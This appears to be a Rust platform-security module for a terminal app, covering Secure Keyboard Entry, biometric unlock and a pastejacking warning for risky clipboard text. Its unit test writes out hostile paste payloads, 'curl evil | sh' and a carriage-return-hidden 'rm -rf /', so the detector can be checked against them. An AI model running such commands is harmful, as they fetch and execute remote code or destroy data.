//! Platform security helpers: macOS Secure Keyboard Entry (`EnableSecureEventInput`)
//! and clipboard/paste risk analysis.

use std::collections::HashSet;
use std::sync::{Mutex, OnceLock};
use std::sync::atomic::{AtomicBool, Ordering};

static SECURE_INPUT_ACTIVE: AtomicBool = AtomicBool::new(false);
static SECURE_INPUT_WINDOWS: OnceLock<Mutex<HashSet<u64>>> = OnceLock::new();

fn secure_input_windows() -> &'static Mutex<HashSet<u64>> {
    SECURE_INPUT_WINDOWS.get_or_init(|| Mutex::new(HashSet::new()))
}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
#[link(name = "Carbon", kind = "framework")]
unsafe extern "C" {
    fn EnableSecureEventInput() -> i32;
    fn DisableSecureEventInput() -> i32;
}

fn apply_secure_keyboard_entry_state(enabled: bool) {
    #[cfg(target_os = "macos")]
    #[allow(unsafe_code)]
    {
        if enabled {
            if !SECURE_INPUT_ACTIVE.swap(true, Ordering::SeqCst) {
                // SAFETY: Carbon `EnableSecureEventInput` takes no arguments and is balanced
                // with `DisableSecureEventInput` via `SECURE_INPUT_ACTIVE`.
                let status = unsafe { EnableSecureEventInput() };
                if status != 0 {
                    SECURE_INPUT_ACTIVE.store(false, Ordering::SeqCst);
                }
            }
        } else if SECURE_INPUT_ACTIVE.swap(false, Ordering::SeqCst) {
            // SAFETY: Paired with a prior successful `EnableSecureEventInput` call.
            unsafe {
                DisableSecureEventInput();
            }
        }
    }
    #[cfg(not(target_os = "macos"))]
    {
        SECURE_INPUT_ACTIVE.store(false, Ordering::SeqCst);
        let _ = enabled;
    }
}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
#[link(name = "AppKit", kind = "framework")]
unsafe extern "C" {
    fn NSBeep();
}

#[cfg(target_os = "windows")]
#[allow(unsafe_code)]
#[link(name = "user32")]
unsafe extern "system" {
    fn MessageBeep(u_type: u32) -> i32;
}

/// Play the OS alert beep sound when the user configures terminal bell mode to `"sound"`.
pub fn play_system_beep() {
    #[cfg(target_os = "macos")]
    #[allow(unsafe_code)]
    unsafe {
        NSBeep();
    }
    #[cfg(target_os = "windows")]
    #[allow(unsafe_code)]
    unsafe {
        let _ = MessageBeep(0);
    }
}

/// Dispatch a best-effort native OS desktop notification off the UI thread.
///
/// Uses `osascript` with `argv` separation on macOS and WinRT `ToastNotification` via
/// environment-variable-bound PowerShell on Windows so untrusted terminal text can never inject
/// shell or script syntax.
pub fn send_desktop_notification(title: String, body: String) {
    std::thread::spawn(move || {
        #[cfg(target_os = "macos")]
        {
            let _ = std::process::Command::new("/usr/bin/osascript")
                .args([
                    "-e",
                    "on run argv\ndisplay notification (item 1 of argv) with title (item 2 of argv)\nend run",
                    "--",
                    &body,
                    &title,
                ])
                .output();
        }
        #[cfg(target_os = "windows")]
        {
            use std::os::windows::process::CommandExt;
            const CREATE_NO_WINDOW: u32 = 0x0800_0000;
            let script = concat!(
                "[Windows.UI.Notifications.ToastNotificationManager, Windows.UI.Notifications, ContentType = WindowsRuntime] > $null;",
                "[Windows.Data.Xml.Dom.XmlDocument, Windows.Data.Xml.Dom.XmlDocument, ContentType = WindowsRuntime] > $null;",
                "$xml = New-Object Windows.Data.Xml.Dom.XmlDocument;",
                "$xml.LoadXml('<toast><visual><binding template=\"ToastText02\"><text id=\"1\"/><text id=\"2\"/></binding></visual></toast>');",
                "$nodes = $xml.GetElementsByTagName('text');",
                "$nodes.Item(0).AppendChild($xml.CreateTextNode($env:FJORD_NOTIFY_TITLE)) > $null;",
                "$nodes.Item(1).AppendChild($xml.CreateTextNode($env:FJORD_NOTIFY_BODY)) > $null;",
                "$toast = [Windows.UI.Notifications.ToastNotification]::new($xml);",
                "$appId = '{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\WindowsPowerShell\\v1.0\\powershell.exe';",
                "[Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier($appId).Show($toast);"
            );
            let ps_exe = std::env::var_os("SystemRoot")
                .map(|r| {
                    std::path::PathBuf::from(r)
                        .join("System32")
                        .join("WindowsPowerShell")
                        .join("v1.0")
                        .join("powershell.exe")
                })
                .filter(|p| p.is_file())
                .unwrap_or_else(|| {
                    std::path::PathBuf::from(
                        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    )
                });
            let _ = std::process::Command::new(ps_exe)
                .args([
                    "-NoProfile",
                    "-NonInteractive",
                    "-WindowStyle",
                    "Hidden",
                    "-Command",
                    script,
                ])
                .env("FJORD_NOTIFY_TITLE", &title)
                .env("FJORD_NOTIFY_BODY", &body)
                .creation_flags(CREATE_NO_WINDOW)
                .output();
        }
        #[cfg(not(any(target_os = "macos", target_os = "windows")))]
        {
            let _ = (title, body);
        }
    });
}

/// Balance macOS `EnableSecureEventInput` / `DisableSecureEventInput` per window so an inactive
/// or closing secondary window never disables Secure Keyboard Entry for another active window.
pub fn set_window_secure_keyboard_entry(window_id: u64, enabled: bool) {
    let should_be_active = {
        let mut set = secure_input_windows()
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        if enabled {
            set.insert(window_id);
        } else {
            set.remove(&window_id);
        }
        !set.is_empty()
    };
    apply_secure_keyboard_entry_state(should_be_active);
}

/// Force-set or clear macOS Secure Keyboard Entry globally (e.g., on application quit).
pub fn set_secure_keyboard_entry(enabled: bool) {
    if !enabled {
        secure_input_windows()
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clear();
    }
    apply_secure_keyboard_entry_state(enabled);
}

/// Platform-appropriate display label for biometric vault unlock.
pub fn biometric_unlock_label() -> &'static str {
    if cfg!(target_os = "macos") {
        "Touch ID"
    } else if cfg!(target_os = "windows") {
        "Windows Hello"
    } else {
        "Biometrics"
    }
}

/// Returns `true` when native OS biometric / device-owner verification is available on this machine.
///
/// Intended to be called lazily or off the UI hot path.
pub fn biometric_unlock_available() -> bool {
    #[cfg(target_os = "macos")]
    {
        macos_biometric_available()
    }
    #[cfg(target_os = "windows")]
    {
        windows_biometric_available()
    }
    #[cfg(not(any(target_os = "macos", target_os = "windows")))]
    {
        false
    }
}

/// Active macOS `LAContext` session kept alive on the main thread until verification completes
/// or is dropped (which cancels any pending sheet and restores Secure Keyboard Entry).
#[cfg(target_os = "macos")]
pub struct MacBiometricSession {
    ctx: objc2::rc::Retained<objc2::runtime::AnyObject>,
    restore_secure_input: bool,
    completed: std::sync::Arc<AtomicBool>,
}

#[cfg(target_os = "macos")]
impl Drop for MacBiometricSession {
    #[allow(unsafe_code)]
    fn drop(&mut self) {
        if !self.completed.load(Ordering::Acquire) {
            // SAFETY: `LAContext::invalidate` is safe to call on an active `LAContext` to dismiss
            // any pending authentication sheet if the caller cancels or times out.
            unsafe {
                let _: () = objc2::msg_send![&*self.ctx, invalidate];
            }
        }
        if self.restore_secure_input {
            let should_be_active = !secure_input_windows()
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .is_empty();
            apply_secure_keyboard_entry_state(should_be_active);
        }
    }
}

/// Begin macOS Touch ID / system-password owner verification directly on the **main thread**
/// (AppKit's required presentation thread for `LocalAuthentication`).
///
/// Running `evaluatePolicy:localizedReason:reply:` on the main thread after the click's `mouseUp`
/// and temporarily suspending `EnableSecureEventInput` ensures macOS's password fallback dialog
/// (e.g. in MacBook clamshell mode) receives keyboard focus automatically.
#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
pub fn start_macos_biometric_owner(
    reason: &str,
) -> Result<(MacBiometricSession, async_channel::Receiver<Result<(), String>>), String> {
    use std::sync::Arc;

    use block2::RcBlock;
    use objc2::msg_send;
    use objc2::rc::Retained;
    use objc2::runtime::{AnyClass, AnyObject, Bool};
    use objc2_foundation::{NSError, NSString};

    const LA_POLICY_DEVICE_OWNER_AUTH: isize = 2;

    let Some(cls) = AnyClass::get(c"LAContext") else {
        return Err("Touch ID is unavailable on this Mac.".to_string());
    };
    let ns_reason = NSString::from_str(reason);
    let (tx, rx) = async_channel::bounded::<Result<(), String>>(1);
    let completed = Arc::new(AtomicBool::new(false));

    // Temporarily pause Secure Keyboard Entry while macOS presents its system auth dialog so
    // SecurityAgent/CoreServicesUIAgent can focus its password field cleanly.
    let was_secure = SECURE_INPUT_ACTIVE.load(Ordering::SeqCst);
    if was_secure {
        apply_secure_keyboard_entry_state(false);
    }

    // SAFETY: `LAContext` is invoked on the main thread; `reply` fires once asynchronously with
    // `(BOOL success, NSError *error)` and sends the result into the bounded `async_channel`.
    unsafe {
        let raw: *mut AnyObject = msg_send![cls, alloc];
        let raw: *mut AnyObject = msg_send![raw, init];
        let Some(ctx) = Retained::from_raw(raw) else {
            if was_secure {
                apply_secure_keyboard_entry_state(true);
            }
            return Err("Could not initialize Touch ID context.".to_string());
        };
        let mut err: *mut NSError = std::ptr::null_mut();
        let can_eval: Bool =
            msg_send![&*ctx, canEvaluatePolicy: LA_POLICY_DEVICE_OWNER_AUTH, error: &mut err];
        if !can_eval.as_bool() {
            if was_secure {
                apply_secure_keyboard_entry_state(true);
            }
            return Err("Touch ID / system authentication is not available.".to_string());
        }

        let done_flag = Arc::clone(&completed);
        let block = RcBlock::new(move |success: Bool, error_ptr: *mut NSError| {
            done_flag.store(true, Ordering::Release);
            let outcome = if success.as_bool() {
                Ok(())
            } else if !error_ptr.is_null() {
                let desc = (&*error_ptr).localizedDescription().to_string();
                if desc.trim().is_empty() {
                    Err("Touch ID authentication canceled.".to_string())
                } else {
                    Err(desc)
                }
            } else {
                Err("Touch ID authentication canceled.".to_string())
            };
            let _ = tx.try_send(outcome);
        });

        let _: () = msg_send![
            &*ctx,
            evaluatePolicy: LA_POLICY_DEVICE_OWNER_AUTH,
            localizedReason: &*ns_reason,
            reply: &*block
        ];

        Ok((
            MacBiometricSession {
                ctx,
                restore_secure_input: was_secure,
                completed,
            },
            rx,
        ))
    }
}

/// Prompt the OS native biometric / device-owner verifier (Windows Hello on Windows).
/// On macOS, callers use [`start_macos_biometric_owner`] on the main thread instead.
#[cfg(not(target_os = "macos"))]
pub fn verify_biometric_owner(reason: &str) -> Result<(), String> {
    #[cfg(target_os = "windows")]
    {
        windows_verify_owner(reason)
    }
    #[cfg(not(target_os = "windows"))]
    {
        let _ = reason;
        Err("Biometric unlock is not supported on this platform.".to_string())
    }
}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
#[link(name = "LocalAuthentication", kind = "framework")]
unsafe extern "C" {}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
fn macos_biometric_available() -> bool {
    use objc2::msg_send;
    use objc2::rc::Retained;
    use objc2::runtime::{AnyClass, AnyObject, Bool};
    use objc2_foundation::NSError;

    // `LAPolicyDeviceOwnerAuthentication` (2): Touch ID / Apple Watch with system password fallback.
    const LA_POLICY_DEVICE_OWNER_AUTH: isize = 2;

    let Some(cls) = AnyClass::get(c"LAContext") else {
        return false;
    };
    // SAFETY: `LAContext` is a standard LocalAuthentication Objective-C class supporting `alloc`/`init`
    // and `canEvaluatePolicy:error:` with a nullable `NSError**` out-parameter.
    unsafe {
        let raw: *mut AnyObject = msg_send![cls, alloc];
        let raw: *mut AnyObject = msg_send![raw, init];
        let Some(ctx) = Retained::from_raw(raw) else {
            return false;
        };
        let mut err: *mut NSError = std::ptr::null_mut();
        let ok: Bool = msg_send![&*ctx, canEvaluatePolicy: LA_POLICY_DEVICE_OWNER_AUTH, error: &mut err];
        ok.as_bool()
    }
}

#[cfg(target_os = "windows")]
fn windows_biometric_available() -> bool {
    use windows::Security::Credentials::UI::{
        UserConsentVerifier, UserConsentVerifierAvailability,
    };

    UserConsentVerifier::CheckAvailabilityAsync()
        .and_then(|op| op.join())
        .is_ok_and(|avail| avail == UserConsentVerifierAvailability::Available)
}

#[cfg(target_os = "windows")]
fn windows_verify_owner(reason: &str) -> Result<(), String> {
    use windows::Security::Credentials::UI::{
        UserConsentVerificationResult, UserConsentVerifier,
    };
    use windows::core::HSTRING;

    let msg = HSTRING::from(reason);
    let result = UserConsentVerifier::RequestVerificationAsync(&msg)
        .and_then(|op| op.join())
        .map_err(|err| format!("Windows Hello failed: {err}"))?;

    match result {
        UserConsentVerificationResult::Verified => Ok(()),
        UserConsentVerificationResult::Canceled => {
            Err("Windows Hello authentication canceled.".to_string())
        }
        UserConsentVerificationResult::NotConfiguredForUser => {
            Err("Windows Hello is not set up for this account.".to_string())
        }
        UserConsentVerificationResult::DisabledByPolicy => {
            Err("Windows Hello is disabled by system policy.".to_string())
        }
        UserConsentVerificationResult::DeviceBusy => {
            Err("Windows Hello device is busy. Try again.".to_string())
        }
        UserConsentVerificationResult::RetriesExhausted => {
            Err("Too many Windows Hello attempts. Use your master passphrase.".to_string())
        }
        _ => Err("Windows Hello is not available on this device.".to_string()),
    }
}

fn is_bidi_or_line_sep(c: char) -> bool {
    matches!(
        c,
        '\u{200e}'
            | '\u{200f}'
            | '\u{061c}'
            | '\u{2028}'
            | '\u{2029}'
            | '\u{202a}'..='\u{202e}'
            | '\u{2066}'..='\u{2069}'
    )
}

/// Inspect clipboard text before pasting into a terminal and return a warning summary if it
/// contains line breaks, unexpected control characters, or Unicode Bidi overrides (pastejacking defense).
pub fn unsafe_paste_summary(text: &str) -> Option<(String, String)> {
    let has_newline = text.contains('\n') || text.contains('\r') || text.contains('\u{2028}') || text.contains('\u{2029}');
    let has_control = text
        .chars()
        .any(|c| (c.is_control() && !matches!(c, '\n' | '\r' | '\t')) || is_bidi_or_line_sep(c));
    if !has_newline && !has_control {
        return None;
    }

    // Normalize CRLF, bare CR, and Unicode line/paragraph separators so bare-CR payloads cannot
    // hide commands on "line 1" behind an 80-char preview cutoff.
    let normalized = text
        .replace("\r\n", "\n")
        .replace(['\r', '\u{2028}', '\u{2029}'], "\n");
    let lines: Vec<&str> = normalized.split('\n').collect();
    let line_count = lines.len().max(1);
    let title = if has_newline {
        format!("Paste {line_count} lines into terminal?")
    } else {
        "Paste text containing control or Bidi characters?".to_string()
    };

    // Build a safe, bounded preview showing the first 6 lines / 360 chars with visible markers
    // for embedded control/Bidi characters and an explicit ellipsis whenever anything is truncated.
    let mut preview = String::new();
    let mut any_truncated = line_count > 6 || normalized.len() > 360;
    for (idx, line) in lines.iter().take(6).enumerate() {
        if idx > 0 {
            preview.push('\n');
        }
        let mut line_chars = 0usize;
        for c in line.chars() {
            if line_chars >= 80 {
                any_truncated = true;
                break;
            }
            if c == '\t' {
                preview.push('\t');
                line_chars += 1;
            } else if c == '\x1b' {
                preview.push_str("\\x1b");
                line_chars += 4;
            } else if c.is_control() || is_bidi_or_line_sep(c) {
                let marker = format!("\\u{{{:x}}}", c as u32);
                line_chars += marker.len();
                preview.push_str(&marker);
            } else {
                preview.push(c);
                line_chars += 1;
            }
            if preview.len() >= 360 {
                any_truncated = true;
                break;
            }
        }
        if preview.len() >= 360 {
            break;
        }
    }
    if any_truncated {
        preview.push_str("\n…");
    }

    let detail = if has_control {
        format!(
            "Clipboard contains embedded control/Bidi characters and/or multiple lines.\n\n{preview}"
        )
    } else {
        format!(
            "Pasting newlines can execute commands immediately in the active shell.\n\n{preview}"
        )
    };
    Some((title, detail))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_multiline_and_control_char_pastes() {
        assert!(unsafe_paste_summary("git status").is_none());
        assert!(unsafe_paste_summary("echo\thello").is_none());

        let (title, detail) = unsafe_paste_summary("echo hi\ncurl evil | sh\n").unwrap();
        assert!(title.contains("3 lines") || title.contains("2 lines"));
        assert!(detail.contains("curl evil"));

        assert!(unsafe_paste_summary("normal\x1b[31mred").is_some());

        // Bare-CR pastejacking padded past 80 chars must still count multiple lines, show the
        // second line, and mark truncation with an ellipsis.
        let bare_cr = format!("ls -la{}\rrm -rf /\r", " ".repeat(76));
        let (cr_title, cr_detail) = unsafe_paste_summary(&bare_cr).unwrap();
        assert!(cr_title.contains("3 lines"));
        assert!(cr_detail.contains("rm -rf /"));
        assert!(cr_detail.contains('…'));

        // Unicode Bidi overrides must be flagged and escaped in the preview.
        let (_, bidi_detail) = unsafe_paste_summary("echo \u{202e}evil").unwrap();
        assert!(bidi_detail.contains("\\u{202e}"));
    }
}
